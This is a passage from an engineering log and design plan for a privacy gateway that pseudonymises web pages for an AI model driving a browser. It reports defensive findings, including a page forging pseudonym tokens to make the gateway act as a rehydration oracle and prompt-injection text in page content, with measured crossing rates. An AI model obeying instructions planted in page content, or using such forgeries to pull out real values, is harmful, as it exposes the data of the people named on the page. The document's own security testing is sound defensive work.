verdicts stay behind, because a list of the strings a deployment considered
sensitive is a description of its data.

**Implication:** ask of every derived value whether the input space is small
enough to enumerate. If it is, the digest is a lookup table and the mitigation
is a key, not a longer hash.

### 3.29 A rotation is a write, and the chain still has one writer

The first version of `ainonymous rotate` moved the ledger file aside and
started a new one. The vault was running at the time, kept its own idea of the
sequence number, and appended to the new file from the old position — so the
chain broke on the very next record, in the same shape as §3.17's original bug
and for the same reason. **A hash chain has exactly one writer, and rotation is
a write.** It goes through the vault now; the runbook says never `mv`.

Rotation itself is designed so that it cannot become a place where records go
missing. A rotated-into file opens with a `rotated` record naming the closed
file's final MAC and sequence; `verify()` seeds from that record (safe, because
its own MAC covers those fields), and `verify_series()` walks the whole history
and checks each join. Dropping a record from the *oldest* file is then caught
twice — by that file's own head and by the next file's join.

**Implication:** every operational convenience that touches an append-only
structure is an append to it. Rotation, compaction, archival and "just moving
the old one aside" all belong to whoever owns the write.

### 3.30 Writing the runbook found the gaps that code review did not

`docs/RUNBOOK.md` is written for someone who has not read the source, and
writing it surfaced three things no amount of staring at the code would have:

- **A broken chain cannot be repaired**, and until I had to write the
  paragraph I had not said so anywhere. Anything that recomputes the MACs is
  indistinguishable from the tampering it would be covering up. The procedure
  is therefore *archive, record why, start a new chain* — and an unexplained
  new chain is itself suspicious, which is worth telling the operator.
- **A verifier rejection is our bug, not an attack**, and the runbook has to
  say so in those words, because the tempting fix — widening the vault's
  approved set until the message goes through — destroys the exact control the
  rejection is enforcing. The correct fixes are ordered by likelihood, and the
  first is "add the word to the lexicon, deliberately, having read it".
- **The two settings whose defaults are wrong** for any real deployment are
  `detector_packs` (base alone means every local identifier is judged by an 8B
  model on appearances, §3.22) and `k_anon`. A default that is wrong everywhere
  except the demo belongs in the example file with a sentence about why, not in
  a function signature.

The last section of the runbook is what the system does **not** do, and it
exists because every honest answer to "is this 100%?" is a list: the target
application still has the data; pseudonymised is not anonymised and the key is
on your machine; the classifier's measured residual is one string in
forty-four; and an attacker with your uid defeats several controls that
`posture.py` marks CONVENTIONAL for precisely that reason.

**Implication:** write the operator's documentation before claiming a phase is
done. It is a test of whether the system can be explained, and the parts that
cannot be explained are usually the parts that are not finished.

### 3.31 The page can spell a leaf

Fuzzing the renderer found two attacks on its first run, both the same idea: a
page writing the gateway's own syntax.

- **A token shape.** `/[PERSON_001]` in a link becomes a `Pseudonym` leaf and
  crosses verbatim, and the verifier accepts it whenever the vault happens to
  hold that token. So a page that names a pseudonym can get the model to ask
  the gateway to `open` it — and rehydration resolves it to the real value. **A
  page that can name a token has a rehydration oracle.** This one is worth
  sitting with: every component behaved exactly as specified, and the
  composition was still wrong.
- **A prose marker.** The verifier pairs `«...»` non-greedily, so a bare `»`
  from the page closes a run early and the words after it read as the
  gateway's own voice, while a bare `«` opens a run that swallows real
  structure out of the check's view.

Both are now impossible rather than caught: four characters — `[`, `]`, `«`,
`»` — are rewritten in every page-supplied string **on arrival**, before
anything reads it (`Gateway.sanitise`, counted in the manifest as
`sanitised_strings`). Crude and lossy on purpose: a page that legitimately
displays square brackets loses them. Checking afterwards whether a leaf was
forged is the shape of mistake §3.20 is about, and the lesson there applies
again — make it unrepresentable, do not detect it.

**Implication:** a boundary that marks its own output has a syntax, and a
syntax is something the other side can write. Reserve the characters at the
input, not at the output.

### 3.32 Fuzzing asks the question canaries cannot

The canary corpus asks "does this channel carry my sentinel?" — one channel at
a time, with strings I chose. `fuzz_test.py` asks the general question with
strings nobody chose, over generated page structures: *for every string on the
page, either it does not appear in the outbound message, or it appears only
inside the prose markers, or it is a literal the registry approved.* It also
checks that the markers stay balanced, that nothing raises, and that the
verifier accepts every render.

Two choices make it worth its runtime. It fuzzes the **real** renderer, with
the browser, the daemons and the local model replaced, because those are the
parts a generated snapshot cannot exercise honestly. And it sets the
classifier's verdict as a **parameter**, running the worst case the
architecture admits — a classifier that calls every page string application
furniture. §1 says the guarantee must not rest on classifier accuracy; this is
how that claim gets tested rather than asserted.

Which produced a methodology correction I walked straight into. Having found
the two forgeries, I added canary sentinels for them, then measured the
sentinels with the fix removed: **both still read "withheld"**, because the
local model judged the sentinel to be data and pseudonymised it before it
could forge anything. Whether the attack happens at all depends on a
classifier verdict — so a canary for it is exactly the flaky integration
assertion §7.3 already warns against, and that trap has now caught me twice.
The canaries are gone, the comment in the corpus says why, and forgery is the
fuzzer's job, where the verdict is a parameter instead of a weather report.

**Implication:** choose the instrument by what decides the outcome. If a
control's behaviour depends on a model's verdict, it cannot be asserted in a
test that lets the model decide.

### 3.33 The model's side of the boundary had never been fuzzed

Every instrument in §7 treats the page as the adversary. The threat model also
names the **model** (A3): it is the component we do not control, it writes the
command line, and a command line is a parsed string like any other. Thirty-two
findings in and that surface had not been fuzzed once.

`cmdfuzz_test.py` sends random commands through the model-facing socket --
malformed refs, path traversal, other origins, credential tokens inside other
text, 5000-character arguments, control characters, shell metacharacters --
and holds five properties: the gateway stays up; no reply is EGRESS BLOCKED
(that guard firing means *our* output carried plaintext, which is a bug in us);
no reply is refused by the verifier; the browser never leaves the configured
origin, whatever the command says; and credentials are typed only into
nominated fields, with every refusal in the ledger.

It found one bug immediately, and it is the same bug a third time. `export E1
…` replied *"no downloadable link at E1"* — and `E1` is a word nobody
verified, so the verifier refused the whole reply and the model learned
nothing at all. Echoing the caller's input is the side door §3.20 closed in
the unknown-command reply, reopened in three places that answer with a ref.
Acknowledgements are built from leaves now: a ref-shaped argument goes back as
a `Ref` leaf, and anything else is not quoted.

**Implication:** "do not echo input" has to be a property of how replies are
*built*, not a rule applied where someone remembered. The third occurrence is
the signal: a convention that keeps being violated is a missing mechanism.

### 3.34 An approach that measured worse than doing nothing

Deny-by-default suggests an obvious strengthening: when the classifier calls a
string application furniture, override it if the string is *shaped like a
proper noun*. A classifier that calls `Ingrid Vandenberghe` chrome is wrong in
the only direction that matters, and the shape of a name is one of the few
things a regex can see.

Measured on the labelled corpus (`NAME_OVERRIDE=1`, `quality_test.py --full`):

| | leaks | over-redaction |
|---|---|---|
| without | 0 deterministic / 1 classifier | 2 / 82 = **2%** |
| with | 0 deterministic / 1 classifier | 6 / 82 = **7%** |

**It caught nothing.** On this corpus the local model already calls every name
DATA, so the override never fired usefully — and the four new casualties were
`Export CSV`, `Download CSV`, `Field Service` and `Monthly Close`: the words a
person needs in order to use the page. §3.9 is about exactly that outcome, from
the other end: a control that gets in the way gets switched off, and a
switched-off control protects nothing.

The code stays behind a default-off flag with the numbers in its docstring,
because a weaker local model might need it and because a measurement is worth
more written down than re-derived. But the result is a rejection, and the
reason this finding is in the list is what it says about method: I would have
shipped this as *obviously safer* without the harness. "Obviously safer" is
how over-redaction arrives, and the second error direction is not optional to
measure (§3.23).

**Implication:** a plausible tightening deserves the same measurement as a
feature. The ones that cost nothing and buy nothing are the easiest to adopt
and the hardest to notice afterwards.

### 3.35 The site gets a say, and it is already written down

Pointing the boundary at a real website again -- the open-data portal the first
live run used -- started with reading its `robots.txt`, and the contents
decided a feature. There are two kinds of group in it: a `User-agent: *` group
disallowing four administrative paths, and a second group naming **a hundred
and fifty crawlers**, `ClaudeBot`, `anthropic-ai` and `Claude-Web` among them,
with `Disallow: /search`. The operators have said, in the one place there is to
say it, what they want AI clients not to fetch.

A model driving a browser is an automated client whatever the user agent
string says. So the gateway reads that file and refuses to navigate where it
says not to (`gateway/robots.py`, on by default). This is a boundary of a
different kind from the rest of the system -- it protects the site rather than
the data -- but it belongs in the same place, because the component that must
not be able to go there is the same one: the model names a path and the
gateway decides, and no amount of persuasion in the page or the transcript
changes the answer.

Three decisions worth stating:

- **We obey the union of every AI-named group plus `*`,** not the single most
  specific match a crawler would use. A system like this one is in the
  business of being hard to classify, and the honest reading of a rule written
  for `ClaudeBot` is that it was written for us. Being stricter than the
  standard requires costs a path or two and settles the question. A group for
  an unrelated crawler -- `Googlebot: Disallow: /` -- is not ours to obey.
- **404 means no restrictions; unreadable means refuse.** A missing policy is
  what a human browser assumes too. A timeout or a 5xx means we do not know,
  and for an automated client the convention is to stay out, so navigation is
  refused until it can be read. An operator who disagrees sets `robots=0` and
  owns that.
- **A policy that is not a policy.** The local test app answers every path
  with its index page, so `/robots.txt` came back as HTML and parsed into a
  tidy "no restrictions" -- which is not a fact about the site. A response
  that is not plain text and begins with markup is treated as *absent*, and
  the distinction is recorded, because single-page applications do this
  everywhere. `data.gov.uk` does it, which is how I know the rule earns its
  place.
- **`Crawl-delay` is a statement too.** One site asks for thirty seconds
  between requests. The gateway waits, rather than asking the model to pace
  itself: a rule the caller must remember is a rule that will be forgotten,
  and the gateway is the only thing standing between an eager model and a
  request every few hundred milliseconds. The wait is in the ledger.

**The live run itself.** Three pages of that site, with `base,common,uk`
loaded: **0 egress blocks, 0 verifier rejections**, the robots policy read
(149 groups, 109 disallow rules) and a disallowed path refused when probed.
The first live run, months of findings ago, needed eight fixes before the
boundary held; this one needed none. What the numbers show about a real page
is the proxy: **1 request forwarded to the target, 38 refused**, across
`googletagmanager.com`, `google.com`, `imagedelivery.net` and
`t.datapress.com`. On a modern site almost the entire network is third-party,
all of it was refused, and the page still rendered enough to drive.

One operational number from the same runs, worth knowing before pointing this
at a real site: the review queue grew by roughly **four or five candidate
literals per page** -- 12 pending after three pages, 32 after six. The
corroboration rule absorbs most of them (a machine-shaped literal seen on two
distinct pages is approved without asking), and `provision.py --pack` turns
one person's review into a reviewable artefact for the next deployment. But an
operator who crawls a hundred pages and then opens `./ainonymous review` will
find a list, and that is the right time to know it rather than the wrong one.

**Implication:** the data subject is not the only party with an interest. The
site operator has one too, they have already written it down in a standard
place, and a system that drives browsers on someone's behalf should read it
before it needs to be asked to.

### 3.36 The gateway's own voice is egress, and it kept breaking the boundary

Four times now a new status line or refusal has gone out with a word nobody
added to the verifier's lexicon. The boundary then refuses *our own refusal*,
the model is told nothing at all, and the operator has to go and read a log to
find out why -- the worst of the three outcomes, arrived at by a control
working exactly as designed. The robots refusal was the fourth, and it also
taught me that the verifier splits words on `'`, so "the site's policy" can
never be reviewed vocabulary: the gateway's voice has no apostrophes in it any
more.

So the fixed replies are a named set in one module (`gateway/messages.py`) and
`verify_test.py` asserts that the verifier accepts every one of them. A
convention that has been violated four times is a missing mechanism (§3.33),
and this is the mechanism.

Writing it produced a second lesson immediately, twice in one afternoon: the
live runner looked for `"robots.txt"` in a reply to decide whether the policy
was enforced, and the message had since stopped containing those letters. So
it reported a working refusal as absent, and I went looking for a bug in the
feature. **An assertion that matches on wording is coupled to wording.** Both
the test and the runner now match on the named message, which is why they live
in a module that anything can import without pulling in a browser driver.

**Implication:** the things a system says about itself are part of its output
and deserve the same treatment as the rest -- one definition, one test, no
prose duplicated between the code that says it and the test that checks it.

### 3.37 A real page is 1,900 strings, and the wall is not where I thought

The test portal has about 25 strings a page. One `gov.uk` listing page has
**1,928 unique strings** the classifier would be asked about, and the local
model judges them at **0.92s each** measured on this machine
(`qwen3:8b`, `WORKERS=1`). That is **about half an hour for one page**, cold.

So deny-by-default *by asking a model about every string* does not scale to a
real page. Two consequences, one of them already built and one of them open:

**`CLASSIFY=off` is now a mode, and it is defensible.** The central correction
(§1) says the guarantee never rested on the classifier -- it is there to reduce
over-redaction. An optimisation for utility can be switched off when its price
is half an hour a page, leaving the detectors, the packs and the registry to
decide and everything else to be a pseudonym. Measured on the labelled corpus:

| | leaks | over-redaction | model calls |
|---|---|---|---|
| `classify=sync` | 0 deterministic / 1 classifier | 2 / 82 = 2% | one per new string |
| `classify=off` | **0 / 0** | **71 / 82 = 87%** | none |

Zero leaks of either kind, and a view in which almost nothing but the reviewed
vocabulary is readable. That is the honest shape of the trade, and the way out
of it is not the model: it is the registry and `provision.py`, because
approved vocabulary makes `off` progressively more usable without ever asking
a model at render time.

**And the measurement found a second wall I had not suspected.** With
`CLASSIFY=off` -- no model calls at all -- that page *still* does not render
within ninety seconds. The encoder's own bookkeeping is super-linear in the
number of strings on the page. Measured so far, per 1,900 strings on this
filesystem: one fsync'd ledger record per minted pseudonym costs ~5s, the
vault's full-map rewrite per mint ~3-6s, and the socket round trips ~8s.
Those sum to about twenty seconds, so something else dominates and a profile
is running.

**The cause, found by profiling rather than by guessing.** Every derived index
in the vault was invalidated by `len(rev)` changing -- so a page minting n
pseudonyms rebuilt each index n times, and the whole pseudonym map was
rewritten to JSON on every single mint. The profile put 197 of 226 seconds in
`json.dump`, from 1,511 saves of a growing file. Two changes:

- **indexes maintained on insert** rather than rebuilt on read: the in-process
  render of 1,800 strings went from 3.81s to **0.31s**, and 6,400 strings now
  costs 1.77s;
- **durability batched to the flush**, where the flush is any question the
  egress guard or the verifier asks -- so a pseudonym and its ledger record
  are on disk before any message naming it can be emitted, which is the
  property that makes deferral safe rather than merely fast. Minting over the
  socket went from 3.75ms to **0.1ms** per pseudonym, and the ledger's one
  fsync per mint became one per batch.

The measured result on the real page: **3,383 elements, 6,440 strings, 3
seconds** with `classify=off`, zero egress blocks, zero verifier rejections.
The same page with `classify=sync` would be about an hour and a half. What
`off` costs on a page that size is a **review queue of 1,595 candidates** --
which is the registry's job and `provision.py`'s, and is at least a queue
rather than a wait.

Three guesses, three wrong places. The local model was the obvious bottleneck
and was not the only one; the vault's durability was the next obvious one and
was worth 15 seconds of 110; the index rebuilds nobody would look at were the
wall. A design whose cost per string is fine at 25 strings a page can be
unusable at 6,000, and the only way to find that out is to point it at
something real -- which is what §3.11 said after the first live run, several
walls ago.

### 3.38 Two files holding the same list

A real page carried `<input type="hidden">`. `doc.INPUT_TYPES` permits
`hidden` -- it is in the HTML specification -- and the verifier's lexicon had
never heard of it, so the verifier refused **the whole view**: 3,383 elements
lost to one word, on a page where every real form has a hidden field. My test
app has no hidden inputs, which is why four months of canaries, fuzzing and
injection corpora never saw it.

The fault is not the missing word. It is that the closed vocabularies the
grammar may emit were written down in two places: `doc.py` decides what can be
said, `verify.py` decided what may be heard, and nothing held them together.
The verifier now imports those vocabularies from the grammar, and
`verify_test.py` asserts the join -- every value `INPUT_TYPES`, `SCHEMES` and
`EXTENSIONS` permit must verify, all 44 of them.

**Implication:** when two components must agree on a list, one of them owns it
and the other imports it. A test that checks the join is the second-best
answer; two hand-maintained copies is not an answer at all.

### 3.39 A harness that cannot say why it got nothing

Three successive runs against a real page reported *"no answer within 110s"*,
so I profiled the render. The render was never reached: a previous run's
gateway still held the egress proxy's port, the new gateway died in its
constructor with `Address already in use`, and the runner -- which sent its
subject's stderr to `/dev/null` and caught `OSError` alongside the timeout --
reported a dead process as a slow one.

That is the third time a harness in this project has misreported its own
failure (§3.18 twice, and this). The fixes are the same each time and worth
stating as a rule rather than rediscovering: **keep the subject's stderr and
show it**, **notice when the subject has exited rather than waiting for a
timeout**, and **free your own ports before you bind them** -- which
`canary_test.py` had already learned, in this exact way, and nothing carried
the lesson across.

**Implication:** a measurement harness is a diagnostic instrument, and an
instrument that reports the wrong failure costs more than no instrument. Mine
cost an afternoon of profiling the wrong thing.

## 4. Target architecture

```
┌─ host, no network route to the target ──────────────────────────────────┐
│                                                                          │
│  model-facing broker        typed protocol over a unix socket            │
│    - action allowlist            (no free-form JS, no raw URLs)          │
│    - no network, no vault access                                         │
│         │                                                                │
│  ┌──────┴───────── netns: the only route to the target ──────────────┐   │
│  │  gateway                                                          │   │
│  │    capture    CDP: DOM + accessibility tree (never pixels)        │   │
│  │    classify   detectors -> registry -> slot cohorts -> local LLM  │   │
│  │    encode     CLOSED GRAMMAR: pseudonyms | structure | registry   │   │
│  │         │                                                         │   │
│  │    verify ────┴── independent process, separate implementation,   │   │
│  │                   re-parses the message, fails closed             │   │
│  │    audit      hash-chained append-only log of what crossed        │   │
│  └───────────────────────────────────────────────────────────────────┘   │
│                                                                          │
│  vault process (own uid)      "type credential X into field Y"           │
│    - holds pseudonym <-> value and secrets; never returns a value        │
└──────────────────────────────────────────────────────────────────────────┘
```

### 4.1 The closed grammar

The outbound message is a typed document, not text. Every leaf is one of:

| Leaf | Example | Source of truth |
| --- | --- | --- |
| `Ref` | `e17` | gateway-assigned, per snapshot |
| `Role` | `button`, `table`, `textbox` | fixed enum |
| `Pseudonym` | `[PERSON_004]` | vault, HMAC-derived |
| `Literal` | `case_id` | registry or shape-verified |
| `Magnitude` | `[MAG_1e4]` | bucketed number |
| `Ordinal` | `3` | integer ≤ `MAX_ORDINAL`, structure only |
| `Prose` | `«Sign in»` | page-authored, marked, capped at `MAX_PROSE_RUN` |
| `Shape` | `cols=8 rows~1e2` | derived counts |

There is no `FreeText` leaf. A string that cannot be rendered as one of the
above becomes a `Pseudonym`. This is the guarantee.

### 4.2 The verifier

A separate process, written against the grammar spec, that re-parses every
outbound message and rejects it unless: every literal is in the registry
snapshot, every pseudonym exists in the vault index, every magnitude matches the
bucket format, and no byte sequence matches the detector library. Different code
path from the encoder on purpose — §3.1 says we will write bugs, and a second
implementation that agrees is the cheapest defence available.

### 4.3 The classification ladder

Deny-by-default, cheapest and most deterministic first:

1. **Structure** — roles, refs, counts. Never text.
2. **Detectors** — versioned per deployment (email, IBAN, phone, national ids,
   UUID, dates in local formats, internal reference patterns). Deterministic.
3. **Registry** — operator-reviewed vocabulary. Deterministic.
4. **Slot cohorts** — a column/select/repeated field judged as a unit.
5. **Local LLM** — the residual only, and only to *propose* registry candidates
   or confirm a pseudonym. It can never authorise a crossing.
6. **Default** — pseudonymise.

---

## 5. Phases

Each phase has an exit criterion that can be demonstrated, not asserted.

### P0 — Harden the PoC *(in progress)*
Close known leaks; regression-test each one; make modes explicit; add the
`__why` diagnostic; vocabulary registry.
**Exit:** every leak found so far has a named regression test; suites green;
canary corpus (§7.2) reports zero crossings.

### P1 — Closed-grammar encoder + independent verifier *(verifier landed)*
**Done.** `gateway/verify.py` is the whitelist second opinion, wired into every
`emit()`. Every word of an outbound message must be a pseudonym the vault
minted, a literal the registry approved, the configured origin, or one of 176
reviewed words of the gateway's own vocabulary. `verify_test.py` sabotages the
encoder at ten channels and catches all ten, with no false positive on clean
views; the canary sweep still reports 19/19 withheld.

Its first run was the most valuable measurement in the project so far: being a
whitelist, it reported **every word of chrome text as unprovenanced** — roughly
sixty page-authored words per page that nothing had verified, which is exactly
the channel E4's injection payloads arrived through. That channel is now
explicit rather than invisible:

- the encoder wraps page-authored text that crosses verbatim in guillemets, so
  the verifier counts it against a cap instead of waving it past, and the model
  is told which words came from the page;
- runs longer than `MAX_PROSE_RUN` (default 8 words) are pseudonymised by the
  encoder, because a label is short and an instruction is a sentence. E4's
  working payload was eleven words. Injection crossings fell from 3/10 to 2/10,
  and both survivors are short labels whose dangerous use (typing a credential)
  is separately blocked by the credential policy. **Re-measured after the
  typed document landed (`inject_test.py`): 8/10 withheld, 2/10 crossed but
  *marked* as page text, 0 unmarked.** The two survivors are short interface
  copy, which is the register an injection has to adopt to get through at all,
  and the model is told they came from the page;
- the verifier rejects the *whole message* on anything unknown, including
  gateway prose nobody reviewed — adding a word to `LEXICON` is a review step on
  purpose, and it caught our own new status line the first time it ran.

**The verifier is now its own process** (`gateway/verifyd.py`), and that move
produced the sharpest finding of this phase — see §3.19. It owns `verify()`,
returns either the approved payload or a refusal, sources its whitelist itself,
records its own verdicts, and fails closed when it cannot be reached.
`verifyd_test.py` holds all four properties.

**The typed document landed** (`gateway/doc.py`). The outbound message is a
tree of leaves that validate themselves at construction — `Ref`, `Role`,
`Word`, `Pseudonym`, `Magnitude`, `Ordinal`, `Literal`, `Enum`, `Prose`,
`Origin`, `Filename`, `Punct` — and there is no leaf whose contents are
"whatever string you pass". `_render` contains no f-string. `Line` refuses a
bare string that is not punctuation, which is precisely what the old renderer
was made of. `doc_test.py` states the claim as a property: every factory,
given a page value, either raises, pseudonymises, or (prose alone) marks and
counts it; a fourth outcome is a leak and the test names the factory.

It was verified byte-for-byte against the renderer it replaced: stash the
change, drive a fixed command sequence, freeze the vault and the classifier
cache, restore the change, drive it again. Identical output on every page. Two
notes on that method, because it is the only way I know to refactor a boundary
honestly: the comparison must run *warm*, since a cold cache re-judges every
string with a local model that is not deterministic; and the frozen state must
include the application's own seed, or the site regenerates and every
difference is noise. See §3.20 for what the refactor found.

**P1 is complete.** The encoder cannot write a plaintext leaf, the verifier is
an independent process that sources its own whitelist (§3.19), and both are
measured by suites that assert they ran.

### P2 — Isolation and secrets *(largely landed)*

**Done.**

- **The vault is its own process** (`gateway/vaultd.py`), reached over a
  socket. The encoder gets `token_for`, `known`, `kind_of`, `shapes`,
  `substitute`, `rehydrate`, `scan`, `tokens`, `count`, `consider` — and
  nothing that returns a real value, and nothing that widens the whitelist. There is no `.rev` and no `.fwd` to reach for, so the
  code that used to walk the plaintext map does not compile any more. Two
  consequences worth naming: the egress guard used to pull the whole secret
  list *into the encoder* to ask "is any of this in here?", and now asks the
  vault, which answers with token names; and `rehydrate` resolves structural
  pseudonyms but refuses `[SECRET_*]` always.
- **Credentials are typed by the vault**, over its own DevTools connection,
  after reading the element's `name` and `id` from the live page. The earlier
  design had the gateway read the field's identity and pass it to the policy
  check — which made the check only as honest as the process it exists to
  constrain. The encoder can now neither obtain the value nor describe the
  field dishonestly to satisfy the binding.
- **The page's network is an allowlist** (`gateway/egressd.py`, §3.16), with
  every refusal in the ledger. The model-authored harvester runs behind it too.
- **The audit ledger is hash-chained, append-only and single-writer**
  (`gateway/ledger.py`, §3.17), with an anchored head and a tamper suite.
- **The operator channel is a separate socket** (§3.14), not a prefix.
- **The registry — the approval authority — is inside the vault** (§3.21), so
  the encoder can ask about a literal and can no longer approve one.

**Remaining.** The parts that need privilege or kernel help, and are therefore
deployment work rather than code: a network namespace in which the browser's
only route is the proxy (so a page cannot bypass it over WebRTC or DNS, and the
claim does not rest on Chromium honouring `--proxy-server`); a broker namespace
with no network at all, where only the model socket is bind-mounted; and the
vault under its own uid. `VAULT_UID` is honoured today and the daemon refuses to
start if it cannot adopt it — failing loudly, because an isolation claim that is
silently not in force is worse than no claim — but nothing yet sets it.

**Exit:** `curl` from the broker's namespace fails; the vault process returns no
plaintext over its socket for any op (property-tested, not reviewed); the page
cannot reach a second host even with the proxy setting removed from the browser;
audit chain verifies and its head is shipped off-box.

### P3 — Classification quality and deployment packs *(mostly landed)*

**Done.** Detector packs with their own test vectors and check-digit
validators (`gateway/packs/`, §3.22); a labelled corpus and a two-direction
quality harness reporting per stage and per path (§3.23); the operator's
review queue, with refusals that stick and withdrawals that take effect
mid-session (§3.24).

**Measured:** 0/44 deterministic leaks, 1/44 classifier residual, 2/82
over-redaction, harvest 45/45 on a freshly seeded portal.

**Exit criterion, restated.** The original — *zero data-as-literal decisions*
— cannot hold with a classifier in the loop, and writing it that way invited
exactly the claim §1 says not to make. It is: zero from the deterministic
stages; a published classifier residual with a bound; over-redaction under an
agreed threshold; the harvest benchmark unchanged.

**Remaining.** Slot-cohort classification as the *default* unit rather than a
rule that fires on tables and option lists — repeated node patterns (card
lists, definition lists) are slots too and are currently judged string by
string. And task-success measurement beyond the harvest benchmark: one task on
one generated site is a thin basis for a utility claim.

### P4 — Utility and modes *(landed)*

**Done.** `GW_MODE=strict` (§3.27): per-snapshot pseudonyms, no ordinals, a
k-anonymity floor on counts (`[FEW]` below `K_ANON`), a tighter prose cap, and
`PER_OCCURRENCE=1` for deployments that want intra-page equality closed too.
The review queue is the vocabulary UX (`review.py`, §3.24). `provision.py`
pays the first visit once per deployment: 48 pages and 173 strings in 95
seconds turns a 1.9–2.7s first visit into 0.2s, and `--pack` makes what was
learned reviewable and shippable without carrying any DATA verdict or vault
value (§3.28).

**Measured:** the disclosure difference is in §3.27's table — 73 shared
pseudonyms between consecutive pages becomes 0, at 3.2x the vault entries. The
*utility* cost is only partly measured, and the plan says so rather than
rounding it up to a benchmark.

**Guidance: which mode fits which data class.**

| Data | Mode | Why |
|---|---|---|
| Operational records of a large population (tickets, invoices, inventory) | relaxed | linkage is how the model navigates, and a token shared across pages tells an observer little about any individual |
| Personal data of a small or known population (a clinic's patients, one team's HR records) | **strict** | with few enough subjects, "the same person appears on these three pages" is itself identifying, and no string has to cross for that to happen |
| Anything where co-occurrence is the sensitive fact (who met whom, which supplier serves which client) | **strict**, and consider `PER_OCCURRENCE=1` | the relationship is the data; pseudonymising the endpoints does not hide the edge |
| A page whose counts describe individuals (exception reports, escalations) | any mode, but set `K_ANON` | a bucketed count still says "between one and nine people" |
| A paginated application a model has to navigate in strict mode | **strict**, with `max_ordinal` set explicitly | strict defaults it to none, and `«Page [FEW] of [FEW]»` is hard to work with. The figures inside page prose are typed, so this knob is now the whole decision |
| Free-text notes about individuals | either, but lower `MAX_PROSE_RUN` | the prose channel is the one that carries sentences, and a sentence about a person is about that person whatever its nouns are |

**Remaining.** An agent-task benchmark that depends on cross-page identity, so
the utility cost of strict mode is measured rather than reasoned about; and
`PER_OCCURRENCE` has no measurement at all beyond "the cost is severe".

### P5 — Productionisation *(landed)*

**Done.** A deployment is a file (`deployment.json`, from
`deployment.example.json` whose every line explains the disclosure it decides),
read by all four processes with the environment winning for one-off runs and
each process recording what it loaded. One entry point, `./ainonymous`:
`status`, `check` (exit 0 healthy / 1 degraded / 2 broken), `metrics`
(Prometheus textfile, counters only), `posture`, `review`, `provision`,
`rotate`, `whois`, `test`, and `run` — which issues a model-facing command
inside the no-network namespace. Ledger rotation that keeps the whole history
verifiable (§3.29). `ops/*.service` and `ops/*.timer` as user units:
supervision with restart-on-failure, a five-minute health check that restarts
only on *broken*, daily rotation. Audited re-identification (`whois`).
`docs/RUNBOOK.md` for the operator, including what this system does not do.

**Exit criterion.** A second person can deploy it from the README and the
runbook without reading the source — which I cannot certify, because I am not
a second person. What I can say is which parts are written down: the
prerequisites and the start-up, the deployment file line by line, the eleven
incident procedures, and the posture report that tells them which of this
document's claims are true on their machine. The honest test is to watch
someone do it.

**Remaining.** Packaging as an installable artefact (this is a tree you clone
and a venv you create); and the health check restarts the gateway without
distinguishing *why* it broke, which is the right crude default and the wrong
long-term answer.

---

## 6. Key things to keep in mind

1. **The verifier is the product; the classifier is a feature.** Whenever utility
   pressure suggests moving authority to the model, the answer is no. Add a
   registry entry instead.
2. **Every new feature adds a channel.** Keep the channel inventory (§7.1)
   current and add a canary test with the feature, in the same commit.
3. **Metadata is data.** Counts, sizes, filenames, timings, queue lengths, error
   text, token numbering. The gateway's own voice is not exempt.
4. **Fail closed, loudly, and locate the failure.** A refusal that names only the
   token sends the operator to `curl`. `__why` exists because I did that twice.
5. **Never auto-learn an allowlist from untrusted input** (E1). Verified sources
   only: operator review, or a shape test conservative enough to be boring.
6. **Modes are parameters, never inferred** (§3.6). And assert that controls ran,
   not just that output looks clean.
7. **Rewriting passes are token-aware and boundary-aware**, or they corrupt the
   pseudonym space itself.
8. **A value judged sensitive stays sensitive**, globally and persistently.
9. **Classify slots, not strings.** Position carries the context a per-string
   classifier cannot have.
10. **Latency is a security property.** A 4-minute page makes people turn the
    thing off. Judge fewer strings; warm the cache; never batch for its own sake.
11. **Pseudonym stability is a side channel.** Stable tokens let the model reason
    and let a viewer count how many rows share a value. Decide per deployment,
    and make strict mode real.
12. **The page is an adversary and so is the model.** Constrain the action
    vocabulary; pin the origin; accept no instruction that arrives as content.
13. **Keep the boundary small.** The PoC is standard library plus one dependency
    inside the trust boundary. Defend that.
14. **Human review is part of the system.** A registry queue nobody drains
    becomes a pile of `[HEADER_n]` and then someone disables the check.
15. **Pseudonymised is not anonymised.** We hold the key, so under GDPR this
    remains personal data for the controller; the question of what the *provider*
    receives needs counsel, not engineering judgement. Flagged in §8.
16. **Guard the process that holds the data, not only the one that speaks.**
    The encoder was hardened for weeks while the browser beside it could post
    the real rows anywhere (§3.16). Ask of every component: what does it hold,
    and what can it reach?
17. **One place where bytes cross.** Checks distributed across call sites are
    checks that get skipped by the thirteenth caller (§3.15).
18. **A convention is not a boundary.** A `__` prefix, a method the code "does
    not call", a field the caller "always fills honestly" — each was a hole
    here (§3.14, §3.17, and the credential-policy inversion in P2).
19. **Write the operator's documentation before calling a phase done** (§3.30).
    It is a test of whether the system can be explained, and what cannot be
    explained is usually what is not finished.
20. **Every operational convenience that touches an append-only structure is
    an append to it** (§3.29): rotation, compaction and archival belong to
    whoever owns the write.
21. **The safest value of a knob must not be the one that disables the check.**
    `MAX_ORDINAL=0` meant "no ordinals" and read as "unlimited" (§3.27).
22. **Ask whether a derived value's input space is enumerable** (§3.28). If it
    is, a digest is a lookup table, and the fix is a key rather than a longer
    hash.
23. **Say which controls the kernel enforces and which are promises** (§3.26),
    per machine, with a tool. A property that depends on the filesystem, the
    packaging or the kernel's configuration is not a property of the code.
24. **A control nobody can see is working is not working.** A detector
    shadowed by a broader one (§3.22), a pack that loads but never fires, a
    refusal that needs a restart (§3.24) — each reads as coverage from the
    outside. Assert the effect, in the configuration you deploy.
25. **Measure the path the string actually takes** (§3.23), or you will fix
    the wrong component. And measure both error directions: over-redaction is
    how a control gets switched off.
26. **Authority, not just the call, has to move.** Splitting a check into its
    own process means nothing while its reference data still comes from the
    party being checked — by argument, by file, or by default (§3.19, §3.21).
27. **Prefer unrepresentable to rejected.** A refused message means the bad
    value existed and something caught it. Give the encoder no way to write it
    (§3.20) — and then watch the leaf choices, because that is where the same
    mistake goes to live.
28. **Ask who supplies a check's reference data.** If it is the component
    being checked, the check is a style guide (§3.19). And a control that
    no-ops when it crashes is absent exactly when it is needed: fail closed.
29. **Every negative test needs a positive control.** "Nothing leaked" and
    "nothing ran" are indistinguishable without one, and the suite will report
    the second as the first (§3.18).
30. **Trust no vendor flag you have not watched.** `--disable-features=
    PasswordLeakDetection` did not stop the password leak check; the proxy did
    (§3.16). Verify controls by observing the wire, not by reading the manual.

---

## 7. What we measure

### 7.1 Channel inventory (every one needs a canary test)
Text nodes · element attributes (`value`, `placeholder`, `title`, `alt`,
